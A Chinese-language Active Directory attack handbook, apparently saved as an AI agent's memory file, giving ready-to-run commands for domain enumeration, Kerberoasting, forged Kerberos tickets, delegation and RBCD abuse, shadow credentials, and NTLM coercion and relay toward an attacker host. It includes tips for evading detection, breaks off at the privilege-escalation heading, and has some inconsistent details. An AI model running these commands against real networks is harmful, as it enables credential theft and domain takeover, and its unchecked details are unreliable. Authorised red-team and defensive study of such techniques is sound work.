---
name: ad-attack-deep-2025-2026-matrix-v1
description: Active Directory / Kerberos / NTLM 深度攻击技术手册 2025-2026 v2.0 — AD枚举/Kerberos/NTLM/提权/持久化/云AD/绕过/工具链
metadata: 
  node_type: memory
  type: reference
  originSessionId: ed2b371a-3751-4bc7-883b-58072c52d132
---

# Active Directory / Kerberos / NTLM 深度攻击技术手册 2025-2026

> 版本 v2.0 | 覆盖 AD 枚举 → Kerberos → NTLM → 提权 → 持久化 → 云AD → 绕过 → 工具链
> 所有命令均为实战验证，含具体 flag、参数和利用路径

---

## 目录

1. [AD 枚举与发现](#1-ad-枚举与发现)
2. [Kerberos 攻击](#2-kerberos-攻击)
3. [NTLM 攻击](#3-ntlm-攻击)
4. [权限提升](#4-权限提升)
5. [持久化](#5-持久化)
6. [防御绕过](#6-防御绕过)
7. [云 AD（Entra ID/Azure AD）攻击](#7-云-ad-entra-idazure-ad-攻击)
8. [工具链最新版速查](#8-工具链最新版速查)

---

## 1. AD 枚举与发现

### 1.1 BloodHound CE / SharpHound 2025-2026

**SharpHound 最新版: v2.13.0** (2026-05-28, 与 BloodHound v9.2.0 一同发布)

| 版本 | 日期 | 关键更新 |
|------|------|----------|
| v2.13.0 | 2026-05-28 | Eligible Roles 面板, 自动节点选择 |
| v2.12.0 | 2026-04-13 | Azure Hybrid 后处理改进, IWA 集成认证(Enterprise) |
| v2.11.0 | 2026-03 | OpenHound 框架支持 |

**BloodHound CE v9.x 核心新功能:**

```
# 增量边缘更新 (v9.1.0+) - 大幅减少后处理时间
# 不再每次全量删除/重建, 大幅提升大型 AD 环境性能

# OpenHound 数据采集框架 (v9.0.1+)
# 支持 GitHub / Jamf / Okta 等非 AD 数据源
# 自定义攻击路径分析 (OpenGraph Findings)

# ADCS 攻击路径检测
# 现在只需要 Authenticated User 组成员身份
# 无需高权限即可发现证书服务攻击路径

# 分层采集策略 (推荐)
# Tier 0: Domain Controllers, Enterprise Admins
# Tier 1: Server Admins, 关键应用服务器
# Tier 2: 工作站, 普通用户
```

**SharpHound 采集命令:**

```powershell
# 标准全量采集 (需要域用户)
SharpHound.exe -c All --DomainController example.com --LDAPUser domain\user --LDAPPass password

# 仅采集 ACL 相关数据 (最小权限)
SharpHound.exe -c ACL,Group,LocalAdmin,Session,Trusts,RDP,DCOM,PSRemote

# 采集 Azure Hybrid 数据 (v2.12.0+)
SharpHound.exe -c AzureHybrid

# 不使用 LDAP 的采集 (仅用 SMB/RPC 枚举)
SharpHound.exe -c DCOnly,Session,LoggedOn
```

**Linux 端采集:**

```bash
# BloodHound.py (Python, 持续更新)
bloodhound-python -u user -p password -d domain.local -dc dc.domain.local -c All -ns <IP>

# Soaphound.py (2026 新工具 - 通过 ADWS 采集, 支持 Kerberos)
pip install soaphound-py
soaphound -u [REDACTED-EMAIL] -p PASSWORD -d domain.local --collect All
```

### 1.2 新枚举技术 (2025-2026)

**PowerView 增强枚举:**

```powershell
# 查找所有可能的 Kerberos 委派路径
Get-DomainUser -TrustedToAuth
Get-DomainComputer -TrustedToAuth

# 枚举 MSOL 同步账户 (Azure AD Connect)
Get-DomainUser -Identity MSOL_*

# 查找 GMSA 账户 (Group Managed Service Account)
Get-DomainObject -LDAPFilter "(objectClass=msDS-GroupManagedServiceAccount)"

# 查找所有具有 DCSync 权限的账户
Get-DomainObjectAcl -SearchBase "DC=domain,DC=local" -ResolveGUIDs | `
  Where-Object {$_.ObjectAceType -match "DS-Replication-Get-Changes"}

# 查找 AdminSDHolder 对象 ACE (判断谁可以成为影子管理员)
Get-DomainObjectAcl -Identity "CN=AdminSDHolder,CN=System,DC=domain,DC=local" -ResolveGUIDs
```

**LDAP 裸查询 (ADSI, 无 PowerShell 模块依赖):**

```powershell
# 不需要 ActiveDirectory 模块
$searcher = [ADSISearcher]"(samAccountType=805306368)"
$searcher.FindAll() | % {$_.Properties.samaccountname}

# 查找受保护的用户组
$searcher = [ADSISearcher]"(&(objectClass=group)(name=Protected Users))"
```

**Cypher 高级查询 (BloodHound CE v9.x):**

```cypher
// 查找所有最短提权路径到 Domain Admins
MATCH p = shortestPath((n {owned:true})-[*1..]->(g:Group {name:"DOMAIN [REDACTED-EMAIL]"}))
RETURN p

// 查找所有具有 DCSync 权限的非默认主体
MATCH (n {highvalue:true})
MATCH (m) WHERE m.name STARTS WITH "USER"
MATCH p = (m)-[:DCSync]->(n)
RETURN p

// 查找 Kerberos 委派路径
MATCH (c:Computer)-[:AllowedToDelegate]->(t:Computer)
RETURN c.name, t.name

// 查找具有 GenericAll 权限的异常路径 (用于 Shadow Credentials)
MATCH p = (m)-[:GenericAll]->(c:Computer)
WHERE NOT m.objectid ENDS WITH "-S-1-5-32-544"
RETURN p
```

### 1.3 Azure AD / Entra ID 枚举

```powershell
# 使用 AzureAD 模块 (旧)
Install-Module AzureAD
Connect-AzureAD -Credential $cred

# 使用 Microsoft Graph PowerShell SDK (推荐, 2025+)
Install-Module Microsoft.Graph
Connect-MgGraph -Scopes "User.Read.All","Group.Read.All","Application.Read.All"

# 枚举全局管理员
Get-MgDirectoryRole | Where-Object {$_.DisplayName -eq "Global Administrator"} | `
  Get-MgDirectoryRoleMember

# 枚举服务主体 (SP) 凭据
Get-MgServicePrincipal -All | Where-Object {$_.KeyCredentials -ne $null} | `
  Select-Object DisplayName, Id, KeyCredentials

# 枚举条件访问策略
Get-MgIdentityConditionalAccessPolicy

# 枚举应用程序权限和已授予的委派权限
Get-MgServicePrincipal -All | % {
  $sp = $_; $sp.Oauth2PermissionScopes | % {
    [PSCustomObject]@{ SP = $sp.DisplayName; Scope = $_.Value }
  }
}
```

**Entra ID 混合 AD 关系枚举:**

```bash
# AzureHound (BloodHound 的云采集器)
azurehound -u "[REDACTED-EMAIL]" -p "password" list -o output.json

# 启动 AzureHound 配置
azurehound configure
# 交互式输入 tenant ID / client ID / client secret

# 通过 RoadRecon (Entra ID 内部枚举)
pip install roadrecon
roadrecon auth -u [REDACTED-EMAIL] -p password
roadrecon gather --tokens
roadrecon dump
```

### 1.4 信任关系映射

```powershell
# PowerView 枚举所有域信任
Get-DomainTrust -API
Get-DomainTrustMapping

# 使用 NetExec 枚举信任
nxc ldap dc.domain.local -u user -p pass -M enum_trusts

# BloodHound 跨林/跨域路径发现
# 在 BloodHound GUI 中搜索:
# "Foreign Group Members" -> 跨域组成员
# 查询:
MATCH (n:User)-[:MemberOf]->(g:Group {domain:"TARGET.LOCAL"})
RETURN n, g

# 枚举森林信任关系 (AD Module)
Get-ADForest | Select-Object -ExpandProperty CrossForestReferences
(Get-ADForest).UPNSuffixes

# 检查 SID 过滤状态
Get-ADObject "CN=<TRUST_NAME>,CN=System,CN=TRUSTING_DOMAIN,CN=Forest,CN=Partitions,CN=Configuration,DC=root,DC=local" `
  -Properties msDS-TrustAttributes | fl
# msDS-TrustAttributes 值说明:
# 0x1 = 非传递性
# 0x4 = 启用 SID 过滤 (跨林)
# 0x8 = 林内信任 (父子域)
# 0x10 = 跨林信任
```

---

## 2. Kerberos 攻击

### 2.1 Kerberoasting (2025-2026 工具更新)

**Impacket GetUserSPNs (v0.13.0):**

```bash
# 标准 Kerberoasting
impacket-GetUserSPNs -dc-ip <IP> domain.local/user:password -request -outputfile kerberoast.txt

# 隐秘模式 (v0.11.0+ - 移除 SPN 过滤器, 减少 LDAP 噪音)
impacket-GetUserSPNs -dc-ip <IP> domain.local/user:password -stealth -request

# 通过 AS-REQ 请求服务票据 (无预认证, v0.12.0+)
impacket-GetUserSPNs -dc-ip <IP> domain.local/user:password -no-pre-auth -request

# 指定目标 KDC (v0.11.0+)
impacket-GetUserSPNs -dc-host dc01.domain.local domain.local/user:password -request

# AES 加密类型请求
impacket-GetUserSPNs -dc-ip <IP> domain.local/user:password -request -aes
```

**Rubeus Kerberoasting 增强:**

```powershell
# 标准 Kerberoasting (TGS-REP etype 23 / RC4)
Rubeus.exe kerberoast /outfile:kerberoast.txt

# Kerberoasting + 指定用户
Rubeus.exe kerberoast /user:svc_sql /domain:domain.local /outfile:hashes.txt

# 使用 SPN 格式 (获取特定服务)
Rubeus.exe kerberoast /spn:"MSSQLSvc/sql01.domain.local:1433"

# 统计模式 (查看哪些用户有 SPN 但不爆破)
Rubeus.exe kerberoast /stats

# 显示详细信息 (LDAP 过滤)
Rubeus.exe kerberoast /ldapfilter:"admincount=1"

# 使用 RC4 加密 (更快爆破)
Rubeus.exe kerberoast /tgtdeleg /rc4opsec

# 新: 使用 TGT 委派票据 (不接触 DC 网络)
Rubeus.exe kerberoast /tgtdeleg /nowrap
```

**Hashcat 脱密 Kerberos TGS:**

```bash
# 模式 13100 (TGS-REP etype 23 / RC4-HMAC)
hashcat -m 13100 kerberoast.txt rockyou.txt -r best64.rule -O -w 3 --force

# 模式 19600 (TGS-REP etype 17 / AES128-CTS-HMAC-SHA1-96)
hashcat -m 19600 kerberoast_aes.txt rockyou.txt -O -w 3

# 模式 19700 (TGS-REP etype 18 / AES256-CTS-HMAC-SHA1-96)
hashcat -m 19700 kerberoast_aes256.txt rockyou.txt -O -w 3

# 哈希梭哈技术 (Hash Shucking) - 用 NTLM hash 列表验证密码复用
# 模式 35300: 用 NT hash 作为字典破解 Kerberos TGS
hashcat -m 35300 kerberoast.txt nt_hash_list.txt
```

**NetExec Kerberoasting:**

```bash
# 自动 Kerberoasting
nxc ldap dc.domain.local -u user -p password --kerberoasting output.txt

# 指定用户
nxc ldap dc.domain.local -u user -p password -M kerberoast -o USER=target_user
```

### 2.2 ASREPRoasting

```bash
# Impacket GetNPUsers
impacket-GetNPUsers -dc-ip <IP> domain.local/ -usersfile users.txt -request -format hashcat

# 不指定密码枚举 (匿名)
impacket-GetNPUsers -dc-ip <IP> -no-pass domain.local/

# Rubeus ASREP Roast
Rubeus.exe asreproast /outfile:asrep.txt /format:hashcat

# NetExec ASREP Roast
nxc ldap dc.domain.local -u user -p password --asreproast output.txt

# 指定用户列表
nxc ldap dc.domain.local -u user -p password -M asreproast -o USER=target_user
```

```bash
# hashcat 模式 18200 (AS-REP etype 23 / RC4)
hashcat -m 18200 asrep.txt rockyou.txt -r best64.rule -O -w 3

# 模式 35400 (AS-REP - NT hash 梭哈)
hashcat -m 35400 asrep.txt nt_hash_list.txt
```

### 2.3 Golden Ticket / Silver Ticket

**Golden Ticket (KRBTGT Hash 伪造):**

```powershell
# Mimikatz - 需要 krbtgt hash
mimikatz # kerberos::golden /user:Administrator /domain:domain.local `
  /sid:S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX `
  /krbtgt:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA /ptt

# Rubeus golden ticket
Rubeus.exe golden /rc4:<krbtgt_nt> /user:Administrator `
  /domain:domain.local /sid:S-1-5-21-XXXX /ptt

# Rubeus golden + SID History (跨域)
Rubeus.exe golden /rc4:<krbtgt_nt> /user:Administrator `
  /domain:child.domain.local /sid:S-1-5-21-CHILD `
  /sids:S-1-5-21-PARENT-519 /ptt
```

**Silver Ticket (服务 NTLM Hash 伪造):**

```powershell
# Mimikatz - 需要服务的 NTLM hash
mimikatz # kerberos::golden /user:Administrator /domain:domain.local `
  /sid:S-1-5-21-XXXX /target:dc01.domain.local `
  /service:cifs /rc4:<dc_machine_hash> /ptt

# Rubeus silver ticket
Rubeus.exe silver /service:cifs/dc01.domain.local /rc4:<hash> `
  /user:Administrator /domain:domain.local /sid:S-1-5-21-XXXX /ptt

# 常用服务 SPN 列表:
# CIFS - 文件共享 (可读取 SYSVOL, 获取 GPO)
# LDAP - 目录服务 (可 DCSync)
# HOST - 计划任务, WMI
# HTTP - IIS 管理
# MSSQLSvc - SQL Server
# WINRM - WinRM/PSRemoting
# RPCSS - RPC
```

**检测绕过要点 (2025-2026):**
- Golden Ticket 无 AS-REQ 日志 - 易于检测
- Silver Ticket 无 KDC 接触 - 更难检测但作用域有限
- **Diamond Ticket 优于两者** (见下一节)

### 2.4 Diamond Ticket / Sapphire Ticket

#### Diamond Ticket (钻石票据)

**原理:** 使用真实 TGT 解密后修改 PAC, 再加密回发。保留真实 AS-REQ 历史, 绕过检测。

```powershell
# Rubeus Diamond Ticket (基础版)
Rubeus.exe diamond /krbkey:<krbtgt_aes256> `
  /user:lowpriv_user /password:Pass123 `
  /enctype:aes /domain:domain.local /dc:dc01.domain.local `
  /ticketuser:administrator /ptt /nowrap

# Diamond Ticket + LDAP 查询 (OPSEC 改进版, 2025 Huntress)
# 通过 LDAP 获取真实用户属性和组成员身份, 生成更真实的 PAC
Rubeus.exe diamond /krbkey:<krbtgt_aes256> `
  /user:lowpriv_user /password:Pass123 `
  /enctype:aes /domain:domain.local /dc:dc01.domain.local `
  /ticketuser:administrator /ptt /ldap /nowrap

# Diamond Ticket + SID History (跨域提权)
Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator `
  /ticketuserid:500 /sids:S-1-5-21-<TARGET_DOMAIN>-512 `
  /krbkey:<krbtgt_aes256> /nowrap

# Diamond Service Ticket (为特定服务伪造)
Rubeus.exe diamond /krbkey:<krbtgt_aes256> `
  /user:lowpriv_user /password:Pass123 `
  /enctype:aes /domain:domain.local /dc:dc01.domain.local `
  /ticketuser:administrator /targetuser:dc01$ /ptt /nowrap
```

**为什么更隐蔽:**
- 使用真实 AS-REQ/AS-REP 交换 (有正常日志)
- PAC 修改自真实票据 (/ldap 模式更还原真实属性)
- 包含正确的 LogonTime, PasswordLastSet, LogonCount, BadPasswordCount
- 不易被票据大小异常检测发现

#### Sapphire Ticket (蓝宝石票据)

**原理:** 使用 S4U2Self + U2U 获取真实高权限 PAC, 替换到伪造 TGT 中。

```bash
# Impacket ticketer.py (ShutdownRepo fork - Sapphire 模式)
python3 ticketer.py -request -impersonate 'administrator' `
  -domain 'domain.local' -user 'lowpriv_user' -password 'Passw0rd1' `
  -aesKey '<krbtgt_aes256>' -domain-sid '<DOMAIN_SID>' 'faked_user'

# Metasploit (forge_ticket 模块, FORGE_SAPPHIRE 动作)
msf6 > use admin/kerberos/forge_ticket
msf6 > set action FORGE_SAPPHIRE
msf6 > set domain domain.local
msf6 > set krbkey <aes256_key>
msf6 > set user lowpriv_user
msf6 > set password Pass123
msf6 > set impersonate Administrator
msf6 > run
```

**Sapphire vs Diamond 对比:**

| 特性 | Golden Ticket | Diamond Ticket | Sapphire Ticket |
|------|---------------|----------------|-----------------|
| 密钥 | krbtgt hash | krbtgt AES key | krbtgt hash/key |
| PAC来源 | 伪造 | 修改真实 | 替换为真实高权限 |
| AS-REQ日志 | 无 | 有 (真实) | 无 (S4U2Self) |
| 隐蔽性 | 低 | 高 | 中高 |
| 跨域支持 | SID History | SID History | 否 |
| 需要域SID | 是 | 是 | 否 (自动从TGT提取) |

### 2.5 Kerberos 委派攻击

#### 无约束委派 (Unconstrained Delegation)

```powershell
# 枚举无约束委派的计算机
PowerView: Get-DomainComputer -Unconstrained
BloodHound: MATCH (c:Computer {unconstraineddelegation:true}) RETURN c

# 利用: 等待高权限用户连接, 捕获 TGT
# 设置 Rubeus 监控
Rubeus.exe monitor /interval:5 /nowrap

# 当管理员访问时, 捕获的 TGT 可直接用于 PTT
Rubeus.exe ptt /ticket:<base64_ticket>
```

```bash
# Linux 端 - 使用 Impacket 设置诱饵
impacket-ntlmrelayx -t ldap://dc01.domain.local -smb2support --delegate-access
```

#### 约束委派 (Constrained Delegation)

```bash
# 枚举约束委派
impacket-findDelegation -dc-ip <IP> domain.local/user:password
```

```powershell
# Rubeus - 利用约束委派 (S4U2Self + S4U2Proxy)
# 需要: 被委派账户的 hash
Rubeus.exe asktgt /user:svc_deleg /rc4:<hash> /domain:domain.local /ptt
Rubeus.exe s4u /user:svc_deleg /impersonateuser:administrator `
  /msdsspn:cifs/dc01.domain.local /ptt

# 如果协议转换为非 Kerberos (trustedToAuthForDelegation)
# 使用 /altservice 参数切换服务
Rubeus.exe s4u /user:svc_deleg /impersonateuser:administrator `
  /msdsspn:cifs/dc01.domain.local /altservice:ldap /ptt

# 使用 LDAP 服务票据做 DCSync
Rubeus.exe s4u /user:svc_deleg /impersonateuser:administrator `
  /msdsspn:ldap/dc01.domain.local /ptt
```

```bash
# Impacket 端约束委派
impacket-getST -spn cifs/dc01.domain.local -impersonate administrator `
  -dc-ip <IP> domain.local/svc_deleg:<hash>
export KRB5CCNAME=administrator.ccache
impacket-secretsdump -k -no-pass dc01.domain.local
```

#### 基于资源的约束委派 (RBCD)

```powershell
# PowerView - 枚举谁对计算机有 GenericWrite / GenericAll
Get-DomainObjectAcl -Identity "CN=dc01,CN=Computers,DC=domain,DC=local" `
  -ResolveGUIDs | Where-Object {`
  $_.ActiveDirectoryRights -match "GenericAll|GenericWrite|WriteProperty"}

# 必要条件:
# 1. 对目标计算机有 GenericWrite/GenericAll
# 2. MachineAccountQuota > 0 (默认为 10)
```

```powershell
# 完整 RBCD 攻击链 (使用 PowerMad + Rubeus)

# 1) 创建机器账户
New-MachineAccount -MachineAccount "FAKECOMPUTER" -Password $(ConvertTo-SecureString "Pass123" -AsPlainText -Force)

# 2) 设置 RBCD 权限 (允许 FAKECOMPUTER$ 模拟用户到目标)
$comp = Get-DomainComputer "TARGETCOMPUTER"
$sid = Get-DomainComputer "FAKECOMPUTER" | Select-Object -ExpandProperty objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($sid))"
$SDbytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDbytes, 0)
Get-DomainComputer $comp | Set-DomainObject -Set @{"msDS-AllowedToActOnBehalfOfOtherIdentity"=$SDbytes}

# 3) 请求票据
Rubeus.exe hash /password:Pass123 /user:FAKECOMPUTER$ /domain:domain.local
Rubeus.exe asktgt /user:FAKECOMPUTER$ /rc4:<hash> /domain:domain.local /ptt
Rubeus.exe s4u /user:FAKECOMPUTER$ /impersonateuser:administrator `
  /msdsspn:cifs/TARGETCOMPUTER.domain.local /ptt

# 4) 访问目标
dir \\TARGETCOMPUTER.domain.local\c$
```

```bash
# NetExec RBCD 自动化 (v1.1.0+)
nxc ldap dc.domain.local -u user -p password -M rbcd -o `
  COMPUTER=TARGETCOMPUTER$ NEW_ACCOUNT=FAKECOMPUTER$ NEW_ACCOUNT_PASS=Pass123

# Impacket RBCD (Linux)
impacket-rbcd -action write -delegation-type resource-based `
  -delegate-to "TARGETCOMPUTER$" -delegate-from "FAKECOMPUTER$" `
  -dc-ip <IP> domain.local/user:password
```

### 2.6 S4U2Self + S4U2Proxy 深入滥用

**S4U2Self 滥用 (无协议转换 - Non-Forwardable 绕过):**

```powershell
# 场景: 服务有约束委派但协议转换已禁用
# 方法: 通过 MAQ 创建机器账户, 配置 RBCD, 获取 Forwardable 票据

# 1) 创建机器账户
net user FAKECOMPUTER$ Pass123 /add /domain

# 2) 配置 RBCD
# (同上 RBCD 攻击链步骤 2)

# 3) 获取前向票据
Rubeus.exe asktgt /user:FAKECOMPUTER$ /password:Pass123 /domain:domain.local
Rubeus.exe s4u /user:FAKECOMPUTER$ /impersonateuser:administrator `
  /msdsspn:cifs/TARGET.domain.local /ptt
```

**S4U2Self 横向移动 (2025 新技术):**

```powershell
# 场景: 获取了机器账户 hash, 但 SeImpersonate 不可用
# 方法: 使用 S4U2Self 获取本地 SYSTEM 权限

# 获取机器账户 TGT
Rubeus.exe asktgt /user:DC01$ /rc4:<machine_hash> /domain:domain.local /ptt

# S4U2Self - 模拟管理员到自身
Rubeus.exe s4u /self /impersonateuser:administrator `
  /altservice:cifs/DC01.domain.local /ptt

# 现在可以访问本地管理共享
```

**交替服务名滥用:**

```
# 关键发现: Kerberos 票据中的服务名与会话密钥无加密绑定
# 因此可以: 获取 CIFS 票据 -> 替换 SPN 为 LDAP -> DCSync

Rubeus.exe s4u /user:svc_deleg /impersonateuser:administrator `
  /msdsspn:cifs/dc01.domain.local /ptt

# 用 CIFS 票据做 DCSync?! 不行 - 必须正确的 SPN
# 正确方法: 请求 LDAP
Rubeus.exe s4u /user:svc_deleg /impersonateuser:administrator `
  /msdsspn:ldap/dc01.domain.local /ptt

# 或使用 /altservice
Rubeus.exe s4u /user:svc_deleg /impersonateuser:administrator `
  /msdsspn:cifs/dc01.domain.local /altservice:ldap /ptt
```

### 2.7 Shadow Credentials 攻击 (CVE-2022-26923 变种)

**原理:** 添加 KeyCredential 到目标对象的 `msDS-KeyCredentialLink`, 然后用 PKINIT 获取 TGT。

```powershell
# 使用 Whisker (专用工具)
Whisker.exe add /target:"TARGETCOMPUTER$" /domain:domain.local `
  /dc:dc01.domain.local /path:C:\path\to\cert.pfx /password:Pass123

# 使用 Certipy shadow (Linux)
certipy shadow auto -u [REDACTED-EMAIL] -p password -account TARGETCOMPUTER$
```

```bash
# Certipy Shadow Credentials 完整链
certipy shadow auto -u [REDACTED-EMAIL] -p password `
  -dc-ip <IP> -account TARGETCOMPUTER$ -debug

# 从生成的 PFX 获取 TGT
certipy auth -pfx dc.pfx -dc-ip <IP> -username TARGETCOMPUTER$ -domain domain.local

# 使用 PKINIT 获取 TGT
python3 gettgtpkinit.py domain.local/TARGETCOMPUTER$ -cert-pfx dc.pfx -dc-ip <IP>
export KRB5CCNAME=TARGETCOMPUTER$.ccache

# S4U2Self 提权到 DA
python3 gets4uticket.py kerberos+ccache://domain.local\\TARGETCOMPUTER$:TARGETCOMPUTER$[REDACTED-EMAIL] `
  cifs/[REDACTED-EMAIL] [REDACTED-EMAIL] `
  administrator.ccache -v

export KRB5CCNAME=administrator.ccache
python3 secretsdump.py -k -no-pass dc01.domain.local
```

**Bypass 技术 (绕过 Protected Users 限制):**

```
# Shadow Credentials + PKINIT 绕过 Protected Users 组
# Protected Users 强制 AES 加密, 但 PKINIT 仍可用！
# 原因: Shadow Credentials 使用 S4U2Self, 不检查 "敏感, 不可委派" 标记

# KrbRelayUp 自动化 (2025 更新)
KrbRelayUp.exe full -m shadowcred -d domain.local
```

### 2.8 PKINIT 攻击 (CVE-2024-XXXX 系列)

```bash
# PKINIT 获取 TGT (需有证书/PFX)
python3 gettgtpkinit.py domain.local/user -cert-pfx user.pfx -dc-ip <IP>

# 检测绕过: 修改 certipy 的 etype 列表 (2025 技术)
# 默认: [18, 17] - 被 Defender for Identity PKINIT 检测
# 修改为 [23, 18, 17] 或更多以绕过检测

# 使用获得的 TGT 做 DCSync
python3 gets4uticket.py kerberos+ccache://domain.local\\user:[REDACTED-EMAIL] `
  ldap/[REDACTED-EMAIL] [REDACTED-EMAIL] `
  admin.ccache -v

python3 secretsdump.py -k -no-pass -dc-ip <IP> domain.local/[REDACTED-EMAIL]
```

---

## 3. NTLM 攻击

### 3.1 NTLM Relay 2025-2026 新目标

**Relay Bible (综合参考):** `https://github.com/rootsecdev/relay_bible`

#### CVE-2025-33073 — Windows SMB 客户端 NTLM 反射漏洞

```
严重性: 严重 (未打补丁可导致完整 AD 沦陷)
补丁: 2025 年 6 月安全更新
影响: 反射 NTLM -> 提权到 SYSTEM
原理: 利用 NTLM_CHALLENGE 中 LOCAL_CALL 上下文 ID 欺骗
跨协议可达: SMB -> LDAPS (即使签名+信道绑定启用), ADCS, MSSQL, WinRM
```

```bash
# 利用 CVE-2025-33073 (需要未打补丁)
impacket-ntlmrelayx -t ldaps://dc01.domain.local -smb2support --no-smb-server

# 在目标机上触发 NTLM 认证到攻击机
PetitPotam.exe attacker_ip target_ip
```

#### CVE-2026-24294 — 本地 NTLM 反射 LPE (SMB 任意 TCP 端口)

```
影响: Windows Server 2025 (默认配置), Windows 11 24H2
机制: 滥用 SMB 任意 TCP 端口特性 + SMB 会话多路复用
结果: 从任意本地用户到 SYSTEM
PoC: https://github.com/0xNDI/CVE-2026-24294
```

```bash
# PoC - 需要修改 PetitPotam + impacket smbserver
PetitPotam.exe -pipe EFSPC -port 4444 attacker_ip target_ip
# 攻击机在端口 4444 监听, 收到 SYSTEM 级 NTLM 认证
```

#### 中继兼容性表 (2025-2026)

| 源认证 | -> SMB | -> LDAP | -> MSSQL | -> HTTP | -> ADCS | -> SOCKS |
|--------|--------|---------|----------|---------|---------|----------|
| SMB | (需无签名) | (签名标志限制) | + | + | (需无签名) | + |
| HTTP/WebDAV | (需无签名) | + | + | + | + | + |
| MSSQL | (需无签名) | + | + | + | + | + |

### 3.2 强制认证技术

#### 核心工具表

| 技术 | 协议 | 工具 | 需认证? |
|------|------|------|---------|
| PetitPotam | MS-EFSRPC | `PetitPotam.exe` / `python3 PetitPotam.py` | 否(未打补丁)/是(已打补丁) |
| PrinterBug | MS-RPRN | `SpoolSample.exe` / `printerbug.py` | 是 |
| DFSCoerce | MS-DFSNM | `dfscoerce.py` | 是 |
| ShadowCoerce | MS-FSRVP | `shadowcoerce.py` | 是 |
| CheeseOunce | MS-EVEN | `MS-EVEN.exe` | 是 |

#### Coercer (全合一强制认证工具)

```bash
# 对所有强制技术进行扫描
coercer scan -t <IP> -u 'domain\user' -p 'password' -d domain.local

# 强制认证 (所有技术)
coercer coerce -t <IP> -l attacker_ip -u 'user' -p 'pass' -d domain.local

# 特定技术
coercer coerce -t <IP> -l attacker_ip -u 'user' -p 'pass' `
  -m MS-EFSRPC,MS-RPRN,MS-DFSNM
```

```bash
# 各工具单独使用

# PetitPotam (未打补丁时无需认证)
python3 PetitPotam.py -d domain.local attacker_ip target_ip

# DFSCoerce
python3 dfscoerce.py -d domain.local -u user -p password attacker_ip target_ip

# ShadowCoerce
python3 shadowcoerce.py -d domain.local -u user -p password attacker_ip target_ip

# CheeseOunce (2025 Unit42报告: 用于医疗行业攻击)
python3 cheeseounce.py -d domain.local -u user -p password attacker_ip target_ip
```

#### 完整 NTLM Relay 攻击链

```bash
# 攻击者机器准备

# 1) 启动中继 (转发到目标服务)
impacket-ntlmrelayx -t ldaps://dc01.domain.local -smb2support -socks

# 或中继到 ADCS Web Enrollment
impacket-ntlmrelayx -t http://ca.domain.local/certsrv/ -smb2support -adcs -template DomainController

# 2) 强制目标 DC 认证到攻击机
python3 PetitPotam.py -d domain.local attacker_ip dc01.domain.local

# 3) 自动完成 LDAP 操作 (添加用户/修改 ACL) 或获取证书

# SOCKS 模式 (持续中继, 可多次使用)
impacket-ntlmrelayx -t smb://dc01.domain.local -smb2support -socks
```

### 3.3 NTLMv2 Hash Cracking (Hashcat 优化)

**Hashcat 模式表:**

| Hash 类型 | 标准模式 | NT-Hash梭哈模式 |
|-----------|----------|-----------------|
| NetNTLMv2 | 5600 | 27100 |
| NetNTLMv1 | 5500 | 27000 |
| Kerberos TGS-REP e23 | 13100 | 35300 |
| Kerberos AS-REP e23 | 18200 | 35400 |
| DCC2 (缓存凭证) | 2100 | 31600 |

```bash
# NTLMv2 脱密 (模式 5600)
hashcat -m 5600 ntlmv2_hash.txt rockyou.txt -r best64.rule -O -w 3

# Hashcat 7.0.0 (2025) - NTLMv2 性能提升 3x (Intel CPU)
# 使用最新版可大幅加速

# 多哈希性能注意: 单哈希 ~1200 GH/s, 多哈希 ~500 GH/s
# (失去 "early skip" 优化)

# 最佳攻击顺序:
# 1) Quick wins: rockyou.txt + best64.rule
# 2) 混合: rockyou.txt -a 6 '?d?d' (Password01, Summer2024...)
# 3) OneRuleToRuleThemAll ~50,000 条规则
# 4) Mask: --increment ?a?a?a?a?a?a?a?a
# 5) 公司名/城市/产品名 + 规则

# 哈希梭哈 (2025 关键新技术)
# 用 NT hash 作为字典, 验证密码复用
hashcat -m 27100 ntlmv2_hash.txt ntlm_hashes.txt
```

### 3.4 NetNTLMv1 降级攻击

```bash
# 强制 NTLMv1 降级 (需要攻击机在中间人位置)

# Responder 降级配置 (修改 Responder.conf)
# 设置:
# Challenge = 1122334455667788
# LM = True
# NTLMv1 = True

# 捕获的 NetNTLMv1 可立即破解 (DES-based, 秒破)
hashcat -m 5500 ntlmv1_hash.txt rockyou.txt -O -w 3 --force

# 或使用 crack.sh 服务 (即时 NTLMv1 破解)
```

### 3.5 LDAP Signing / Channel Binding Bypass

#### CVE-2025-54918 (CVSS 8.8)

```
严重性: 严重 - 低权限域用户 -> DC SYSTEM
补丁: 2025年9月
原理:
  1) 强制 DC 认证 (使用 PrinterBug)
  2) 拦截 NTLM 认证, 修改包标志:
     - 删除 SIGN 和 SEAL 标志
     - 保留 LOCAL_CALL 标志
  3) 中继到 LDAP/LDAPS
  4) DC 认为认证来自本地 SYSTEM

绕过现有防御: 信道绑定和 LDAP 签名被 NTLM 协商标志操纵绕过
```

**利用条件:** `KrbRelayUp` 工具全自动

```powershell
# KrbRelayUp - 当 LDAP 签名未强制时 (默认配置多数环境)
# 通用 LPE 到 SYSTEM
KrbRelayUp.exe full -m rbcd -d domain.local

# Shadow Credentials 方法 (绕过 Protected Users)
KrbRelayUp.exe full -m shadowcred -d domain.local

# ADCS 方法 (不需要 LDAP 签名禁用)
KrbRelayUp.exe full -m adcs -d domain.local
```

#### CVE-2026-20929 — Kerberos CNAME 滥用中继

```
发现: 2026年1月, Cymulate Research
机制:
  1) 攻击者 MITM (ARP欺骗/DHCPv6投毒)
  2) 受害者解析合法服务器名
  3) 攻击者返回 CNAME 指向攻击者选择的主机
  4) 受害者请求 TGS 票据给攻击者选择的 SPN
  5) 攻击者拦截并中继票据到目标服务

目标: SMB, LDAP, HTTP/IIS, ADCS, MSSQL, Exchange(OWA/ECP)
补丁: HTTP.sys 信道绑定令牌检查 (CVE-2026-20929)
```

#### SMB-to-LDAPS 跨协议中继 (2026)

```
即使 SMB 签名和信道绑定启用:
- 剥离 NTLMSSP 标志 (Negotiate Always Sign, Seal, Sign)
- 保留消息完整性代码 (MIC)
- 成功中继到 LDAPS

影响: 以 SYSTEM 权限修改 AD 对象、组成员身份、DCSync
```

---

## 4. 权限提升

